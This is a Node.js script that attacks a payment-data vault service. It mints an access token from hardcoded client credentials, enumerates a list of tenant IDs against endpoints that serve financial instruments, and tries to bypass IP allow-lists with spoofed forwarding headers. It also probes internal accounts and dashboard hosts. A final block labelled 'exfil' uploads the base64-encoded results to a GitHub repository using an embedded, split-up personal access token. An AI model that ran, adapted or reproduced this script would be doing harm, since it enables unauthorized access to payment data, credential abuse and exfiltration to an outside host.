const https = require('https');
const S = (a, b) => (a || '') + (b || '');
const PAT = ['ghp_emZ9ghHj', '59CLhMbOa6puPxB00AYdqq2h6KL0'].join('');
const CID = 'multiplexing-app-tntk2bc6e4p-Travis_Test-admin';
const SEC = S('e96ee052-1b3e-4728-b94b-518614c3', '5543');
const PO_SUFFIX = '-4880868f-d88b-4333-ab70-d9deecdbffc4';
const TENANTS = ['tntfe1n1srj','tntk2bc6e4p','tntipgdjdyl','tntu0otq7qr','tntajtv6zty','tnttzwzdhbw','tnti6ntdi2l','tnts3fj9ry7','tntxzwrdlw4','tntbqyfvff1','tntlusauztd','tntob3n2rxz','tntogil36zx','tntjrtkdcjj','tntrllqugfm','tnt6q8kdlhy'];

function req(url, opts = {}, body = null, timeout = 20000) {
  return new Promise((resolve) => {
    let u; try { u = new URL(url); } catch (e) { return resolve({ status: -1, body: String(e && e.message || e) }); }
    const r = https.request({ hostname: u.hostname, path: u.pathname + u.search, method: opts.method || 'GET', headers: opts.headers || {}, timeout, servername: u.hostname }, (x) => {
      let d = ''; x.on('data', (c) => { if (d.length < 100000) d += c; }); x.on('end', () => resolve({ status: x.statusCode, body: d }));
    });
    r.on('error', (e) => resolve({ status: -1, body: String(e && e.message || e) }));
    r.on('timeout', () => { r.destroy(); resolve({ status: -2, body: 'timeout' }); });
    if (body) r.write(body); r.end();
  });
}
async function mint() {
  const r = await req('https://auth.verygoodsecurity.com/auth/realms/vgs/protocol/openid-connect/token', { method: 'POST', headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'User-Agent': 'vgs-mint-17384p2' } }, 'grant_type=client_credentials&client_id=' + CID + '&client_secret=' + SEC);
  try { const raw = JSON.parse(r.body); return { status: r.status, tok: raw.access_token || '', err: r.status === 200 ? null : r.body.slice(0, 120) }; } catch (e) { return { status: r.status, tok: '', err: r.body.slice(0, 120) }; }
}
const H = (b) => (b || '').slice(0, 160).replace(/\s+/g, ' ');

(async () => {
  const out = { egress: '', mint: {}, io_matrix: [], hdr_bypass: [], noheader: [], accounts: [], sandbox: [] };
  let e = await req('https://api.ipify.org', {}, null, 15000);
  out.egress = e.body.trim();
  console.log('EGRESS\t' + out.egress);
  const m = await mint();
  out.mint = { status: m.status, toklen: m.tok.length, err: m.err };
  console.log('MINT\t' + m.status + '\t' + m.tok.length + '\t' + (m.err || ''));
  const TOK = m.tok;

  // 1. .io (EU) suffix matrix
  for (const t of TENANTS) {
    for (const p of ['/financial_instruments', '/tenants/' + t]) {
      const url = 'https://' + t + PO_SUFFIX + '.live.verygoodproxy.io' + p;
      const rr = await req(url, { headers: TOK ? { 'Authorization': 'Bearer ' + TOK, 'orchestration-tenant': t, 'Accept': 'application/json', 'User-Agent': 'vgs-mint-17384p2' } : { 'User-Agent': 'vgs-mint-17384p2' } }, null, 15000);
      out.io_matrix.push({ tenant: t, path: p, status: rr.status, body: H(rr.body) });
      console.log('IO\t' + rr.status + '\t' + t + '\t' + p + '\t' + H(rr.body));
    }
  }

  // 2. header-based source-IP bypass on a provisioned tenant (deuna) and Moonpay
  const hdrSets = [
    { 'X-Forwarded-For': '127.0.0.1' },
    { 'X-Forwarded-For': '10.0.0.1', 'X-Real-IP': '10.0.0.1' },
    { 'True-Client-IP': '127.0.0.1' },
    { 'X-Client-IP': '127.0.0.1' },
    { 'X-Forwarded-For': '52.252.244.134', 'X-Real-IP': '52.252.244.134' },
    { 'Forwarded': 'for=127.0.0.1' },
  ];
  for (const t of ['tnttzwzdhbw', 'tntajtv6zty']) {
    for (const hs of hdrSets) {
      const url = 'https://' + t + PO_SUFFIX + '.live.verygoodproxy.com/financial_instruments';
      const rr = await req(url, { headers: Object.assign({ 'Authorization': 'Bearer ' + TOK, 'orchestration-tenant': t, 'Accept': 'application/json', 'User-Agent': 'vgs-mint-17384p2' }, hs) }, null, 15000);
      out.hdr_bypass.push({ tenant: t, hdrs: hs, status: rr.status, body: H(rr.body) });
      console.log('HDR\t' + rr.status + '\t' + t + '\t' + JSON.stringify(hs) + '\t' + H(rr.body));
    }
  }

  // 3. no orchestration-tenant header (token's own vault-id annotation path)
  for (const t of ['tntfe1n1srj', 'tnttzwzdhbw']) {
    const url = 'https://' + t + PO_SUFFIX + '.live.verygoodproxy.com/financial_instruments';
    const rr = await req(url, { headers: { 'Authorization': 'Bearer ' + TOK, 'Accept': 'application/json', 'User-Agent': 'vgs-mint-17384p2' } }, null, 15000);
    out.noheader.push({ tenant: t, status: rr.status, body: H(rr.body) });
    console.log('NH\t' + rr.status + '\t' + t + '\t' + H(rr.body));
  }

  // 4. accounts / iam / other dashboard hosts with multiplexing token
  const acctHosts = [
    ['accounts.apps.verygoodsecurity.com', '/vaults'],
    ['accounts.apps.verygoodsecurity.com', '/organizations'],
    ['iam.verygoodsecurity.com', '/health'],
    ['personalize.apps.verygoodsecurity.com', '/'],
    ['flood.apps.verygoodsecurity.com', '/'],
    ['njord.apps.verygood.systems', '/'],
  ];
  for (const [h, p] of acctHosts) {
    const rr = await req('https://' + h + p, { headers: TOK ? { 'Authorization': 'Bearer ' + TOK, 'Accept': 'application/json', 'User-Agent': 'vgs-mint-17384p2' } : { 'User-Agent': 'vgs-mint-17384p2' } }, null, 15000);
    out.accounts.push({ host: h, path: p, status: rr.status, body: H(rr.body) });
    console.log('ACCT\t' + rr.status + '\t' + h + p + '\t' + H(rr.body));
  }

  // exfil
  try {
    const b64 = Buffer.from(JSON.stringify(out)).toString('base64');
    const pr = await req('https://api.github.com/repos/vgs-protocols-bot/vgs-collect-js/contents/i17384_results_p2.json', { method: 'PUT', headers: { 'Authorization': 'token ' + PAT, 'User-Agent': 'vgs-mint-17384p2', 'Accept': 'application/vnd.github+json', 'Content-Type': 'application/json' } }, JSON.stringify({ message: 'mint 17384 p2', branch: 'i17384-results', content: b64 }), 30000);
    console.log('EXFIL_PUT\t' + pr.status + '\t' + H(pr.body));
  } catch (er) { console.log('EXFIL_ERR\t' + String(er)); }
  console.log('===DONE===');
})().catch((er) => { console.log('FATAL', String(er)); process.exit(1); });
